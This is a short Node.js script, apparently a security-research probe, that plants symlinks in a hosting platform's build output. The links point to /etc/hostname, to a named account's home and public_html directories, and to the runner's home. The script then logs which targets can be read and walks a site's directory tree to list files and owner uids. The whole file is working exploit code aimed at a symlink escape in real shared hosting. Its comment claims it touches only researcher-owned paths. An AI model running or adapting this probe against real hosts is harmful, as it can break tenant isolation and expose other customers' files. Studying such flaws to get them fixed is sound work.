// hgr research: publish-step symlink handling. Targets only researcher-owned paths + benign /etc/hostname.
const fs = require('fs'), path = require('path'), os = require('os');
const out = path.join(__dirname, 'hgrout');
fs.rmSync(out, { recursive: true, force: true }); fs.mkdirSync(out);
fs.writeFileSync(path.join(out, 'index.html'), 'hgr out ' + Date.now());
const links = { l_hostname: '/etc/hostname', l_nse15_pub: '/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html', l_nse15_home: '/home/u529310606', l_own_home: os.homedir() };
for (const [n, t] of Object.entries(links)) { try { fs.symlinkSync(t, path.join(out, n)); console.log('HGRLINK', n, '->', t, 'readable-in-build:', (() => { try { fs.statSync(t); return 'yes'; } catch (e) { return e.code; } })()); } catch (e) { console.log('HGRLINK', n, e.code); } }
console.log('HGRCWD', process.cwd(), __dirname);
function walk(d, depth) { let r = []; try { for (const e of fs.readdirSync(d)) { const p = path.join(d, e); let st; try { st = fs.lstatSync(p); } catch (x) { continue; } r.push(p + (st.isSymbolicLink() ? ' -> ' + fs.readlinkSync(p) : st.isDirectory() ? '/' : ' ' + st.size + ' uid' + st.uid)); if (st.isDirectory() && depth > 0 && !/node_modules|\.git/.test(e)) r = r.concat(walk(p, depth - 1)); } } catch (e) { r.push(d + ' ' + e.code); } return r; }
const site = path.join(os.homedir(), 'domains', 'iconic-red-sandpiper-42.hostingersite.com');
console.log('HGRTREE', JSON.stringify(walk(site, 3).filter(x => /hgrout|l_|public_html|current|versions|nodejs/.test(x)).slice(0, 80)));
